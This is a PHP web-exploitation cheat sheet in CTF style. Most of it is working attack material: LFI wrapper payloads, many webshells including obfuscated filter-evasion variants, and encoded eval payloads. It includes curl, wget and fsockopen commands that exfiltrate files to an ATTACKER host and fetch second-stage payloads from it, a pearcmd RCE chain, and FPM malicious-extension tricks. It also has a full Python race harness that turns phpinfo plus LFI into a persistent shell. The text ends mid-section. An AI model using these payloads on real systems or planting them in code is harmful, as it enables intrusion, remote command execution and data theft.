# PHP

## First Checks

```text
/?file=php://filter/convert.base64-encode/resource=index.php
/?page=data://text/plain,<?=`$_GET[0]`?>
/?page=php://input
/?page=expect://id
/?page=zip://shell.jpg%23shell.php
/?page=phar://upload.jpg/test.txt
```

Source/config targets:

```text
composer.json
composer.lock
.env
config.php
index.php
vendor/autoload.php
/proc/self/environ
/proc/self/cmdline
```

Dangerous sinks to search:

```bash
rg -n "include|require|eval|assert|system|exec|shell_exec|passthru|popen|proc_open|unserialize|preg_replace|create_function|extract|parse_str|call_user_func|ReflectionFunction|file_get_contents|move_uploaded_file" .
```

## Source Disclosure

When an LFI or arbitrary-read primitive exists, read PHP source through a base64 filter so the file is not executed and output is not mangled:

```text
/?file=php://filter/convert.base64-encode/resource=index.php
/?file=php://filter/read=convert.base64-encode/resource=config.php
/?file=php://filter/convert.base64-encode/resource=/proc/self/environ
```

Decode the result with `base64 -d`, then pivot to newly discovered paths.

Backup, editor, and VCS artifacts to test from a known filename:

```text
index.php.bak
index.php~
index.php.old
index.php.orig
index.php.save
index.php.swp
.index.php.swp
index.php.txt
index.phps
.git/HEAD
.git/config
.git/index
.svn/entries
.hg/requires
.env
composer.json
composer.lock
vendor/composer/installed.json
package.json
Dockerfile
docker-compose.yml
phpinfo.php
```

Suffixes are not universally mapped: `.phps` needs a source-highlighting handler, `.git` needs exposed VCS files, and archives must sit under a served path. Also try app-specific backup names and archives such as `www.zip`, `html.zip`, `backup.zip`, `site.zip`, and `source.zip`.

Exposed git repositories can be reconstructed and searched for history/secrets:

```bash
git-dumper http://TARGET/.git/ ./src
git log --all --stat
git grep -nE 'password|secret|api[_-]?key|token'
```

If PHP-CGI is exposed, `?-s` may disclose highlighted source (see [PHP-CGI Argument Injection](#php-cgi-argument-injection)). An exposed `phpinfo()` leaks paths, settings, and environment values (see below). Leaked source and composer files supply class names and library versions for [Deserialization](deserialization.md); leaked include code and paths feed [LFI](lfi.md).

## Config and phpinfo Triage

Exposed `phpinfo()` output or a small PHP snippet reveals which chains are viable:

```php
<?php
foreach (['PHP_VERSION', 'PHP_SAPI', 'PHP_OS_FAMILY', 'PHP_INT_SIZE', 'PHP_ZTS'] as $c) {
    echo $c, '=', defined($c) ? constant($c) : 'n/a', "\n";
}
foreach ([
    'disable_functions', 'disable_classes', 'open_basedir',
    'allow_url_fopen', 'allow_url_include',
    'file_uploads', 'upload_tmp_dir', 'upload_max_filesize', 'post_max_size',
    'max_file_uploads', 'enable_post_data_reading',
    'output_buffering', 'zlib.output_compression', 'output_handler',
    'session.save_path', 'session.upload_progress.enabled',
    'error_log', 'error_log_mode', 'sendmail_path', 'extension_dir',
    'ffi.enable', 'ffi.preload',
] as $k) {
    echo $k, '=', ini_get($k), "\n";
}
var_dump(extension_loaded('imagick'), extension_loaded('ffi'), extension_loaded('pcntl'));
if (class_exists('Imagick')) {
    var_dump(Imagick::getVersion());
}
echo php_uname(), "\n";
?>
```

Without code execution, read the same values from `phpinfo()`: `Loaded Configuration File`, `Scan this directory`, `Server API`, environment variables, `$_SERVER`, and `$_FILES`.

```text
PHP version/build/architecture/ZTS -> extension and exploit compatibility.
disable_functions / disable_classes -> remaining sinks and bypass options.
open_basedir -> allowed file trees; Unix sockets are not restricted by it.
allow_url_fopen / allow_url_include -> remote fetch and URL-wrapper inclusion.
file_uploads, upload_tmp_dir, upload_max_filesize, post_max_size, max_file_uploads,
enable_post_data_reading -> upload and temp-file races.
output_buffering, zlib.output_compression, output_handler, implicit_flush
-> whether phpinfo() can stream the temp filename before shutdown.
session.save_path, session.upload_progress.* -> session poisoning and upload-progress races.
error_log, error_log_mode, sendmail_path -> log inclusion, mail, and LD_PRELOAD chains.
extension_dir, extension, ffi.enable, ffi.preload -> FPM and FFI capabilities.
Imagick/ImageMagick version and policy.xml -> delegate/coder exposure.
```

`disable_functions` removes internal functions at startup; `ini_set()` and `.user.ini` cannot restore them, and FPM `PHP_VALUE` can make `phpinfo()` display an empty list while previously removed functions stay uncallable. `open_basedir` can be tightened at runtime but not safely loosened. Treat exposed `phpinfo()` as a finding: remove it from production.

## Webshell

Small command shells:

```php
<?=`$_GET[0]`?>
<?=`$_REQUEST[0]`?>
<?=`$_COOKIE[0]`?>
<?=$_GET[0]($_GET[1]);?>
<?=($_GET[0])($_GET[1]);?>
<?=$f=$_GET[0];$f($_GET[1]);?>
<?=system($_GET[0]);?>
<?=exec($_GET[0]);?>
<?=passthru($_GET[0]);?>
<?=shell_exec($_GET[0]);?>
<?=system($_SERVER['HTTP_X_CMD']);?>
<?=shell_exec(getenv('HTTP_X_CMD'));?>
<?php system($_GET[0]); ?>
<?php passthru($_REQUEST[0]); ?>
<?php echo shell_exec($_POST[0]); ?>
<?php $f='sys'.'tem'; $f($_GET[0]); ?>
<?php array_map('system', $_GET); ?>
<?php assert($_GET[0]); ?>
<?php eval($_POST[0]); ?>
```

Legacy short shells:

```php
<?=`$_GET[0]`?>
${_GET}{0}('id');
${~'%A0%B8%BA%AB'}{0}('id');
${~\xa0\xb8\xba\xab}{0}(${~\xa0\xb8\xba\xab}{1}); // use 0=assert&1=system('id');
```

Call:

```text
/shell.php?0=id
/shell.php?0=cat%20/flag*
/shell.php?0=system&1=id
curl -X POST http://HOST/shell.php -d '0=id'
```

Request sources:

```php
<?php system($_POST['cmd']); ?>
<?php system($_COOKIE['cmd']); ?>
<?php system($_SERVER['HTTP_X_CMD']); ?>
<?php system(getenv('HTTP_X_CMD')); ?>
<?php $j=json_decode(file_get_contents('php://input'),true);system($j['cmd']); ?>
<?php parse_str(file_get_contents('php://input'),$p);system($p['cmd']); ?>
```

```bash
curl -H 'X-Cmd: id' http://HOST/shell.php
curl -b 'cmd=id' http://HOST/shell.php
curl -H 'Content-Type: application/json' -d '{"cmd":"id"}' http://HOST/shell.php
```

More command runners:

```php
<?=`id`;?>
<?=`$_GET[0]`;?>
<?php echo shell_exec($_GET[0]); ?>
<?php $o=[];exec($_GET[0],$o);echo implode("\n",$o); ?>
<?php $h=popen($_GET[0],'r');while(!feof($h)){echo fread($h,4096);}pclose($h); ?>
<?php $p=proc_open($_GET[0],[1=>['pipe','w']],$pipes);echo stream_get_contents($pipes[1]); ?>
<?php pcntl_exec('/bin/sh',['-c',$_GET[0]]); ?>
```

`exec()` returns only the last output line unless you collect `$o`. Backticks and `shell_exec()` return the full output string. `pcntl_exec()` is CLI-only and usually unavailable in web SAPIs.

### Function Name Obfuscation

Use when `system`, `exec`, `shell_exec`, `assert`, `eval`, or `passthru` is matched as a literal string:

```php
<?=$_=strrev('metsys');$_($_GET[0]);?>
<?=$_=strrev('tressa');$_($_GET[0]);?>
<?=$_=str_rot13('flfgrz');$_($_GET[0]);?>
<?=$_=str_rot13('nffreg');$_($_GET[0]);?>
<?=$_=base64_decode('c3lzdGVt');$_($_GET[0]);?>
<?=$_=base64_decode('cGFzc3RocnU=');$_($_GET[0]);?>
<?=$_=hex2bin('73797374656d');$_($_GET[0]);?>
<?=$_=implode('',['s','y','s','t','e','m']);$_($_GET[0]);?>
<?=$_=chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);$_($_GET[0]);?>
<?=$_=('sys'.'tem');$_($_GET[0]);?>
<?=$_=('s'.'y'.'s'.'t'.'e'.'m');$_($_GET[0]);?>
<?=$_=('!!!!!!'^'RXRUDL');$_($_GET[0]);?>
<?=$_=("\x73\x79\x73\x74\x65\x6d");$_($_GET[0]);?>
<?=$_=("\163\171\163\164\145\155");$_($_GET[0]);?>
<?=(strrev('metsys'))($_GET[0]);?>
<?=call_user_func(strrev('metsys'),$_GET[0]);?>
```

Works as `?0=id` or `?0=cat%20/flag*`.

`strrev()` maps `system` -> `metsys`, `assert` -> `tressa`, `passthru` -> `urhtssap`, and `shell_exec` -> `cexe_llehs`. `str_rot13()` maps `system` -> `flfgrz` and `assert` -> `nffreg`.

Generate names locally:

```php
<?php
$f = 'system';
echo strrev($f), "\n";
echo str_rot13($f), "\n";
echo base64_encode($f), "\n";
echo bin2hex($f), "\n";
echo implode(',', array_map('ord', str_split($f))), "\n";
?>
```

```text
metsys
flfgrz
c3lzdGVt
73797374656d
115,121,115,116,101,109
```

### Legacy Eval-Like Sinks

Use when `eval` is filtered or you need an older code-execution primitive:

```php
<?php eval($_POST[0]); ?>
<?php assert($_GET[0]); ?>
<?php @assert($_POST[0]); ?>
<?php $f=create_function('',$_GET[0]);$f(); ?>
<?php preg_replace('/.*/e',$_GET[0],'.'); ?>
<?php preg_replace('/x/e','system("id")','x'); ?>
```

Send raw PHP code without tags, for example `0=system('id');` (for `preg_replace` `/e`, send an expression such as `system('id')`).

- `assert()` evaluates string input in PHP 5 and PHP 7; it no longer evaluates strings in PHP 8.
- `preg_replace()` with `/e` is removed in PHP 7.
- `create_function()` is deprecated in PHP 7.2 and removed in PHP 8.
- `eval()` is a language construct, not a function, so `disable_functions` cannot disable it directly.

### Encoded Eval Payloads

When the code body is logged, filtered, or blocked by keyword, encode it before `eval`:

```php
<?php eval($_POST[0]); ?>
<?php eval(base64_decode($_POST[0])); ?>
<?php eval(str_rot13($_POST[0])); ?>
<?php eval(strrev($_POST[0])); ?>
<?php eval(hex2bin($_POST[0])); ?>
<?php eval(urldecode($_POST[0])); ?>
<?php eval(rawurldecode($_POST[0])); ?>
<?php eval(convert_uudecode($_POST[0])); ?>
<?php eval(gzinflate(base64_decode($_POST[0]))); ?>
<?php eval(gzuncompress(base64_decode($_POST[0]))); ?>
```

Send PHP code without `<?php` tags, for example `system($_GET[0]);`.

Hardcoded examples:

```php
<?php eval(base64_decode('c3lzdGVtKCRfR0VUWzBdKTs=')); ?>
<?php eval(str_rot13('flfgrz($_TRG[0]);')); ?>
<?php eval(gzinflate(base64_decode('K64sLknN1VCJd3cNiTaI1bQGAA=='))); ?>
<?php eval(gzuncompress(base64_decode('eJwrriwuSc3VUIl3dw2JNojVtAYAN0sFfQ=='))); ?>
```

Generators:

```php
<?php
$code = 'system($_GET[0]);';
echo "base64:  ", base64_encode($code), "\n";
echo "rot13:   ", str_rot13($code), "\n";
echo "reverse: ", strrev($code), "\n";
echo "hex:     ", bin2hex($code), "\n";
echo "gzinflate:", base64_encode(gzdeflate($code)), "\n";
echo "gzuncompress:", base64_encode(gzcompress($code)), "\n";
?>
```

```python
import base64
import zlib

code = b"system($_GET[0]);"

raw = zlib.compressobj(9, zlib.DEFLATED, -15)
deflated = raw.compress(code) + raw.flush()
print("gzinflate:", base64.b64encode(deflated).decode())
print("gzuncompress:", base64.b64encode(zlib.compress(code)).decode())
```

Read-only flag shells when command execution is blocked:

```php
<?=file_get_contents("/flag")?>
<?=readfile("/flag")?>
<?=highlight_file(__FILE__)?>
<?=show_source("/var/www/html/index.php")?>
<?=print_r(scandir("/"))?>
<?=var_dump(glob("/flag*"))?>
<?=implode("\n",glob("/*"))?>
<?=implode("\n",file("/etc/passwd"))?>
<?=base64_encode(file_get_contents("/flag"))?>
<?=json_encode(scandir("/"))?>
<?php $d=new DirectoryIterator("/");foreach($d as $f)echo $f."\n";?>
```

Write a second-stage shell:

```php
<?=file_put_contents("/tmp/s.php",'<?=`$_GET[0]`?>')?>
<?=file_put_contents("/tmp/s.php",base64_decode("PD89YCRfR0VUWzBdYDs/Pg=="))?>
<?=file_put_contents($_GET[0],file_get_contents('php://input'))?>
<?=copy("http://ATTACKER/s.txt","/tmp/s.php")?>
<?=file_put_contents("/tmp/s.php",file_get_contents("http://ATTACKER/s.txt"))?>
<?=fwrite(fopen("/tmp/s.php","w"),'<?=$_GET[0]($_GET[1]);?>')?>
<?=move_uploaded_file($_FILES["f"]["tmp_name"],"/tmp/s.php")?>
<?=rename("/tmp/upload","/var/www/html/s.php")?>
```

Write arbitrary content from the request body to a chosen path:

```bash
curl 'http://HOST/shell.php?0=/var/www/html/s.php' --data-binary '<?=`$_GET[0]`?>'
```

`copy()` and `file_get_contents()` on `http://` need `allow_url_fopen=On`. `move_uploaded_file()` needs a multipart upload with field `f`.

Callback helpers:

```php
<?php call_user_func($_GET[0],$_GET[1]);?>
<?php call_user_func_array($_GET[0],$_GET[1]);?>
<?php array_map($_GET[0],[$_GET[1]]);?>
<?php array_map($_GET[0],array_slice($_GET,1));?>
<?php array_filter([$_GET[1]],$_GET[0]);?>
<?php filter_var($_GET[1],FILTER_CALLBACK,["options"=>$_GET[0]]);?>
<?php register_shutdown_function($_GET[0],$_GET[1]);?>
<?php (new ReflectionFunction($_GET[0]))->invoke($_GET[1]);?>
<?php Closure::fromCallable($_GET[0])($_GET[1]);?>
```

If the callback returns a value instead of printing, wrap the call in `echo` or use `print_r`/`var_dump` as the callback.

For `call_user_func`, pass `?0=system&1=id`. For `call_user_func_array`, pass the arguments as an array: `?0=system&1[]=id`.

```text
?0=system&1=id
?0=file_get_contents&1=/flag
?0=printf&1[]=CBC{%s}&1[]=test
```

Function + argument over request parameters:

```php
<?=$_=$_GET;$_[0]($_[1]);?>
<?=$_=$_POST;$_[0]($_[1]);?>
<?=$_=$_REQUEST;$_[0]($_[1]);?>
```

```text
?0=system&1=id
?0=print_r&1=scandir&2=/
```

Nested call for functions that do not print:

```php
<?=$_=$_GET;$_[0]($_[1]($_[2]));?>
<?=$_=$_POST;$_[0]($_[1]($_[2]));?>
```

```text
?0=print_r&1=file_get_contents&2=/flag.txt
?0=var_dump&1=scandir&2=/
```

### Blind, Staged, and Exfil

Capture output when the response is empty or direct command output is blocked:

```php
<?php system($_GET[0]." > /tmp/o 2>&1");echo file_get_contents("/tmp/o"); ?>
<?php echo shell_exec($_GET[0]." 2>&1"); ?>
<?php file_put_contents("/tmp/o",shell_exec($_GET[0]));echo file_get_contents("/tmp/o"); ?>
```

```text
?0=cat%20/flag*
?0=ls%20-la%20/var/www/html
```

Exfiltrate over HTTP when you cannot read the response:

```php
<?=shell_exec('curl -s "http://ATTACKER/?x=$(cat /flag | base64 -w0)"')?>
<?=file_get_contents('http://ATTACKER/?x='.urlencode(file_get_contents('/flag')))?>
<?=shell_exec('curl -F f=@/flag http://ATTACKER/')?>
<?=shell_exec('wget -qO- --post-file=/flag http://ATTACKER/')?>
```

If `allow_url_fopen=Off` or outbound HTTP tools are missing, try `fsockopen()`:

```php
<?php $s=fsockopen('ATTACKER',80);fwrite($s,"GET /?x=".urlencode(file_get_contents('/flag'))." HTTP/1.0\r\nHost: ATTACKER\r\n\r\n");?>
```

Keep these older constrained payloads around; they are still useful in filters:

Without alphanumeric:

```php
<?php $_="{"; $_=($_^"<").($_^">;").($_^"/"); ?> <?=${'_'.$_}["_"](${'_'.$_}["__"]);?>
```

Without spaces webshell:

```php
<?=$_=${'_'.('{{{'^'<>/')};$_[0]($_[1]);?>
<?=$_=${'_'.('{{{'^'<>/')};$_[0]($_[1]($_[2]));?>
```

Without space and alphanumeric:

```php
<?=$_=${'_'.('{{{'^'<>/')};$_['__']($_['___']);?>
<?=$_=${'_'.('{{{'^'<>/')};$_['__']($_['___']($_['____']));?>
```

Multiple arguments through `call_user_func_array`:

```php
<?=$_=$_GET;$_[0]($_[1],$_[2]);?>
<?=$_=$_GET;$_[0]($_[1],$_[2],$_[3]);?>
```

```text
?0=file_put_contents&1=/tmp/x.php&2=<?=`$_GET[0]`?>
?0=call_user_func_array&1=file_put_contents&2[]=/tmp/x.txt&2[]=hello
```

No parentheses:

```php
<?=include"/flag"?>
<?=require"/flag"?>
<?=print`$_GET[0]`?>
```

No quotes:

```php
<?=`$_GET[0]`?>
<?=$_GET[0]($_GET[1])?>
<?=include$_GET[0]?>
```

No semicolon:

```php
<?=system($_GET[0])?>
<?=`$_GET[0]`?>
```

No `<?php` long tag:

```php
<?=`$_GET[0]`?>
<script language=php>system($_GET[0]);</script>
```

No `system` string:

```php
<?=$_=("sys"."tem");$_($_GET[0]);?>
<?=$_=str_rot13("flfgrz");$_($_GET[0]);?>
<?=$_=base64_decode("c3lzdGVt");$_($_GET[0]);?>
```

No spaces:

```php
<?=$_=${'_'.('{{{'^'<>/')};$_[0]($_[1]);?>
<?=$_=${'_'.('{{{'^'<>/')};$_[0]($_[1]($_[2]));?>
```

```text
?0=system&1=id
?0=print_r&1=file_get_contents&2=/flag.txt
```

No alphanumeric in shell body:

```php
<?php $_="{"; $_=($_^"<").($_^">;").($_^"/"); ?><?=${'_'.$_}["_"](${'_'.$_}["__"]);?>
<?=$_=${'_'.('{{{'^'<>/')};$_['__']($_['___']);?>
<?=$_=${'_'.('{{{'^'<>/')};$_['__']($_['___']($_['____']));?>
```

```text
?_GET[_]=system&_GET[__]=id
?__=system&___=id
?__=print_r&___=file_get_contents&____=/flag.txt
```

Non-alphanumeric and no quotes, using request parameter `0=function&1=arg`:

```php
<?=$_=[]..1;$_=${$_[6].$_[3].$_[4].$_[3].$_[3]^($_^$_[5]).+1625};$_[0]($_[1]);
```

```bash
curl 'http://HOST/shell.php' -d '0=system&1=id'
curl 'http://HOST/shell.php' -d '0=system&1=cat /flag*'
```

GET variant:

```php
<?=$_=[]..1;$_=$_[1].$_[1].$_[1].$_[3]^-575..-1;$$_[0]($$_[1]);
```

```bash
curl 'http://HOST/shell.php?0=system&1=id'
```

POST variant:

```php
<?=$_=[]..1;$_=$_[1].$_[3].$_[3].$_[3].$_[4]^-1.2.-1;$$_[0]($$_[1]);
```

```bash
curl 'http://HOST/shell.php' -X POST -d '0=system&1=id'
```

No quotes via `INF` string:

```php
<?=$_=9**999...1;$_=801..-1^($_[4].+92..$_[0])^$_;$$_[0]($$_[1]);
<?=$_=-9**999...1;$_=4408..-1^$_^$_[3].$_[0].$_[6].$_[0].$_[1];$$_[0]($$_[1]);
```

PHP 7 underscore-constant variants:

```php
<?=$_=[]._;$_=_.($_[2].$_[2].$_[3]^575.._);$$_[0]($$_[1]);
<?=$_=[]._;$_=_.($_[3].$_[4].$_[3].$_[3]^1625.._);$$_[0]($$_[1]);
```

Extended no-alnum shell for non-printing file reads:

```php
<?=$_=[]._;$_=${_.($_[2].$_[2].$_[3]^575.._)};$_[0]($_[1]($_[2],$_[3]));
```

```text
0=print_r&1=call_user_func_array&2=file_put_contents&3[]=/tmp/x.txt&3[]=hello
```

If warnings break output, try prefixing the type-cast expression with `@` in array/string based shells.

## Wrappers

Read source:

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/zlib.deflate/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=/flag
```

Execute through include:

```text
data://text/plain,<?=`$_GET[0]`?>
data://text/plain;base64,PD89YCRfR0VUWzBdYDs/Pg==
php://input
expect://id
```

Archive wrappers:

```text
zip://upload.jpg%23shell.php
phar://upload.jpg/shell.txt
compress.zlib://file.gz
```

Create zip wrapper payload:

```bash
echo '<?=`$_GET[0]`?>' > shell.php
zip shell.jpg shell.php
```

## Type Juggling

Loose comparison:

```php
0 == "a"
"0e12345" == "0e54321"
[] == false
null == false
```

Magic hashes:

```text
md5("240610708") = 0e462097431906509019562988736854
md5("QNKCDZO")   = 0e830400451993494058024219903391
sha1("aaroZmOk") = 0e66507019969427134894567494305185566735
```

Payload shapes:

```json
{"password":0}
{"password":true}
{"password":[]}
```

Common bugs:

```php
if ($_GET["h"] == md5($secret)) {}
if (strcmp($_GET["p"], $password) == 0) {}
if (in_array($_GET["role"], ["user", "admin"])) {}
```

Try:

```text
?h=0
?p[]=x
?role=0
```

## Variable Override

Look for `extract($_GET)`, `parse_str`, variable variables, or merging user arrays into config.

```text
?is_admin=1
?role=admin
?debug=1
?GLOBALS[flag]=1
?_SESSION[admin]=1
?config[debug]=1
```

Array confusion:

```text
id[]=1
id[0]=1
id[$ne]=1
file[]=index.php
```

## Deserialization

PHP serialized probes:

```text
O:8:"stdClass":1:{s:1:"x";s:1:"y";}
a:1:{s:5:"admin";b:1;}
b:1;
i:0;
N;
```

Look for magic methods:

```php
__wakeup
__destruct
__toString
__call
__get
__invoke
```

PHAR metadata deserialization can trigger through file functions if a vulnerable gadget is autoloaded:

```text
file_exists("phar://upload.jpg/a")
is_file("phar://upload.jpg/a")
getimagesize("phar://upload.jpg/a")
exif_read_data("phar://upload.jpg/a")
```

## Sessions / Temp Files

Session file inclusion:

```text
/var/lib/php/sessions/sess_<PHPSESSID>
/tmp/sess_<PHPSESSID>
```

Set session content, then include the session file:

```http
Cookie: PHPSESSID=pwn

name=<?=`$_GET[0]`?>
```

Upload progress temporary session content:

```text
PHP_SESSION_UPLOAD_PROGRESS=<?=`$_GET[0]`?>
```

See [LFI](lfi.md) for the full session upload-progress race loop and cleanup notes.

### phpinfo() Upload Temp-File Race

Classic LFI-to-RCE race when an application exposes `phpinfo()` output **and** an include sink you control:

1. Verify `file_uploads=On`, `enable_post_data_reading=On`, a usable `upload_tmp_dir` (or system default), enough `upload_max_filesize`/`post_max_size`, and that the LFI can reach the temp directory.
2. POST a multipart file containing a small stager to the `phpinfo()` page. PHP creates a temp file and prints its path as `$_FILES[...]['tmp_name']`; it is deleted when the phpinfo request finishes.
3. Inflate query/cookie/User-Agent/other request fields with several KB of padding so `phpinfo()` streams enough output while the temp file still exists. Parse the partial response **incrementally** for `tmp_name` (HTML arrows may be `=&gt;`; PHP 8.1+ also prints client-supplied `full_path`, which is not the server temp path).
4. As soon as the full temp path is known, send the LFI request for that path from a second connection. If inclusion wins the race, the stager runs and writes a persistent shell before PHP deletes the temp file.

Stager placed inside the multipart file:

```php
<?php
file_put_contents('/tmp/.p.php', '<?=`$_GET[0]`?>');
echo 'RACE_OK';
?>
```

Minimal Python 3 race harness (adapt host, endpoints, parser, and payload; run only against authorized targets):

```python
#!/usr/bin/env python3
import html
import re
import socket
import threading
from urllib.parse import quote

HOST, PORT = 'target.local', 80
PHPINFO = '/phpinfo.php'
LFI = '/lfi.php?file=%s'
THREADS = 10
BOUND = '---------------------------racebound'
PAD = 'A' * 6000
PAYLOAD = (b"<?php file_put_contents('/tmp/.p.php', '<?=`$_GET[0]`?>'); "
           b"echo 'RACE_OK'; ?>")
BODY = (f'--{BOUND}\r\nContent-Disposition: form-data; name="f"; filename="x.txt"\r\n'
        f'Content-Type: text/plain\r\n\r\n').encode() + PAYLOAD + f'\r\n--{BOUND}--\r\n'.encode()
REQ1 = (f'POST {PHPINFO}?x={PAD} HTTP/1.1\r\nHost: {HOST}\r\n'
        f'Cookie: p={PAD}\r\nUser-Agent: {PAD}\r\nAccept-Language: {PAD}\r\n'
        f'Content-Type: multipart/form-data; boundary={BOUND}\r\n'
        f'Content-Length: {len(BODY)}\r\n\r\n').encode() + BODY
TMP = re.compile(r'\[tmp_name\](?:\s*=>)?\s*(?:Array\s*\(\s*\[\d+\]\s*=>\s*)?'
                 r'((?:/|[A-Za-z]:\\)[^\s<)]+)')

def race():
    a = socket.create_connection((HOST, PORT), 5)
    b = socket.create_connection((HOST, PORT), 5)
    try:
        a.sendall(REQ1)
        buf = b''
        while len(buf) < 2_000_000:
            chunk = a.recv(4096)
            if not chunk:
                return False
            buf += chunk
            text = html.unescape(buf.decode('utf-8', 'ignore'))
            text = re.sub(r'<[^>]*>', ' ', text)
            m = TMP.search(text)
            if not m:
                continue
            tmp = m.group(1)
            req = (f'GET {LFI % quote(tmp, safe="/")} HTTP/1.1\r\n'
                   f'Host: {HOST}\r\nConnection: close\r\n\r\n')
            b.sendall(req.encode())
            out = b''
            while len(out) < 1_000_000:
                chunk = b.recv(4096)
                if not chunk:
                    break
                out += chunk
            return b'RACE_OK' in out
        return False
    finally:
        a.close()
        b.close()

hit = threading.Event()

def worker():
    while not hit.is_set():
        try:
            if race():
                hit.set()
        except OSError:
            pass

for _ in range(THREADS):
    threading.Thread(target=worker, daemon=True).start()

if hit.wait(60):
    print('[+] temp file included; use /tmp/.p.php?0=id')
else:
    print('[-] race not won; check buffering, padding, limits, and tmp path')
```

Caveats:

```text
phpinfo() flags must include INFO_VARIABLES; phpinfo(INFO_MODULES) does not print $_FILES.
phpinfo() output and any reverse proxy/CDN/WAF may buffer the response; zlib.output_compression or output handlers hurt the race.
Use the exact absolute tmp_name; upload_tmp_dir may not be /tmp.
The stager must finish before request shutdown deletes the temp file; writing a second file is more reliable than a reverse shell.
If the include sink appends .php or open_basedir blocks the temp dir, this exact race fails; modern PHP rejects %00 truncation.
lfito_rce automates variants with adjustable threads/suffixes: https://github.com/roughiz/lfito_rce
```

## pearcmd / peclcmd

If LFI can include PHP files and query args are parsed like CLI argv:

```text
/?+config-create+/<?=system($_GET[0]);?>+/tmp/s.php&file=/usr/local/lib/php/pearcmd.php
/?file=/tmp/s.php&0=id
/?+install+--force+--installroot+/tmp/pwn+http://ATTACKER/pkg.tgz&file=/usr/local/lib/php/peclcmd.php
```

## PHP-FPM / FastCGI

PHP-FPM is a FastCGI server, not an HTTP server. If you can reach its TCP listener or Unix socket directly, through SSRF (`gopher://`), or via server-side PHP sockets, you control the FastCGI parameters, including `SCRIPT_FILENAME` and per-request PHP configuration.

### Find the Listener

Common endpoints (TCP 9000 is convention, not mandatory):

```text
127.0.0.1:9000
127.0.0.1:9001
/run/php/php-fpm.sock
/run/php/php8.2-fpm.sock
/var/run/php/php7.4-fpm.sock
/var/run/php5-fpm.sock
/run/php-fpm/www.sock
/tmp/php-cgi.sock
```

Collection paths:

```text
/proc/net/unix
/proc/net/tcp
/etc/php/*/fpm/pool.d/*.conf
/etc/php/*/fpm/php-fpm.conf
/etc/nginx/sites-enabled/*
/etc/nginx/conf.d/*
/etc/apache2/sites-enabled/*
```

Checks:

```bash
nmap -sV -p 9000,9001 TARGET
```

If `phpinfo()` says `Server API: FPM/FastCGI`, FPM is in use. With libfcgi installed, probe a listener directly:

```bash
SCRIPT_FILENAME=/var/www/html/index.php SCRIPT_NAME=/index.php REQUEST_METHOD=GET \
  cgi-fcgi -bind -connect 127.0.0.1:9000
```

FPM status and ping pages exist only if configured (`pm.status_path`, `ping.path`; both disabled by default). Try HTTP routes first (`/status?full`, `/ping`), or raw FastCGI:

```bash
SCRIPT_FILENAME=/status SCRIPT_NAME=/status REQUEST_METHOD=GET \
  cgi-fcgi -bind -connect 127.0.0.1:9000
SCRIPT_FILENAME=/ping SCRIPT_NAME=/ping REQUEST_METHOD=GET \
  cgi-fcgi -bind -connect 127.0.0.1:9000
```

Nginx path-info misconfiguration: when Nginx forwards `.php`-ending paths to FPM without a `try_files`/existence check and `cgi.fix_pathinfo=1` is active, a request for an uploaded image with a fake PHP suffix can make FPM walk back to the existing image and execute it:

```text
/uploads/shell.jpg/x.php?0=id
```

Upload `shell.jpg` containing `<?=`$_GET[0]`?>`. Whether this works depends on the Nginx location regex, `fastcgi_split_path_info`, `cgi.fix_pathinfo`, and `security.limit_extensions` (default `.php .phar`).

### FastCGI Request Shape

Minimal responder parameters:

```text
GATEWAY_INTERFACE=FastCGI/1.0
REQUEST_METHOD=POST
SCRIPT_FILENAME=/var/www/html/index.php
SCRIPT_NAME=/index.php
REQUEST_URI=/index.php
DOCUMENT_ROOT=/var/www/html
SERVER_PROTOCOL=HTTP/1.1
REMOTE_ADDR=127.0.0.1
CONTENT_TYPE=application/x-www-form-urlencoded
CONTENT_LENGTH=<length of stdin body>
PHP_VALUE=<newline-separated ini directives>
PHP_ADMIN_VALUE=<newline-separated ini directives>
```

`stdin` is the request body. `SCRIPT_FILENAME` must be an existing script the pool can execute, and `security.limit_extensions` defaults to `.php .phar`.

Generate a payload with Gopherus for SSRF:

```bash
git clone https://github.com/tarunkant/Gopherus
cd Gopherus
python2 gopherus.py --exploit fastcgi
```

Provide an existing script path (for example `/usr/share/php/PEAR.php` or `/var/www/html/index.php`) and a command. Gopherus emits a `gopher://127.0.0.1:9000/_...` payload. If the SSRF client base64-encodes or normalizes the path, decode/re-encode the raw FastCGI bytes rather than modifying text inside them. From PHP, you can also open the socket directly and write the generated FastCGI records:

```php
<?php
$s = stream_socket_client('unix:///run/php/php-fpm.sock', $errno, $errstr, 3);
if ($s) {
    fwrite($s, base64_decode('<base64-encoded FastCGI request records>'));
    echo stream_get_contents($s);
    fclose($s);
}
?>
```

Gopherus' default payload executes PHP code from stdin and therefore fails if command functions are disabled. Continue with `PHP_VALUE`/`PHP_ADMIN_VALUE` below for stronger primitives. See [SSRF](ssrf.md) for reaching internal listeners.

### PHP_VALUE and PHP_ADMIN_VALUE

`PHP_VALUE` sets per-request PHP settings; `PHP_ADMIN_VALUE` sets admin-locked values. PHP-FPM applies them regardless of the normal ini changeable mode, but settings read only at process startup (and functions already removed by `disable_functions`) are a different matter. Values passed this way remain in the worker for later requests, and `PHP_ADMIN_VALUE` stays locked (PHP-FPM manual warning).

Typical `PHP_VALUE` payload with `auto_prepend_file=php://input`:

```ini
allow_url_fopen = On
allow_url_include = On
open_basedir = /
auto_prepend_file = php://input
```

Send the matching request body and query string:

```php
<?php system($_GET[0]); ?>
```

```text
REQUEST_METHOD=POST
QUERY_STRING=0=id
CONTENT_LENGTH=<byte length of the body>
```

`php://input` inclusion needs `allow_url_include=On` (and `allow_url_fopen`). A local file works without URL wrappers:

```ini
auto_prepend_file = /var/www/html/uploads/shell.jpg
```

Caveat about `disable_functions`:

```text
PHP_VALUE=disable_functions= (or empty admin value) may make phpinfo() show an empty list,
but functions removed at PHP startup typically remain uncallable.
Use PHP_VALUE to relax open_basedir and prepend code; do not rely on clearing disable_functions.
```

`PHP_ADMIN_VALUE` turns direct FPM access into RCE through things PHP loads or invokes:

Malicious extension loading:

```ini
extension_dir = /tmp
extension = evil.so
```

Requirements: a writable/readable path for the `.so` (for example `/tmp`), an extension compiled for the exact target PHP version, ABI, architecture, and thread safety (NTS/ZTS), and a valid `SCRIPT_FILENAME` request. The extension can register a function that the prepended PHP body calls, or run code during request initialization. Existing implementations:

```text
https://github.com/w181496/FuckFastcgi
https://github.com/BorelEnzo/FuckFastcgi
```

Pure-PHP `sendmail_path` variant (no `.so` upload):

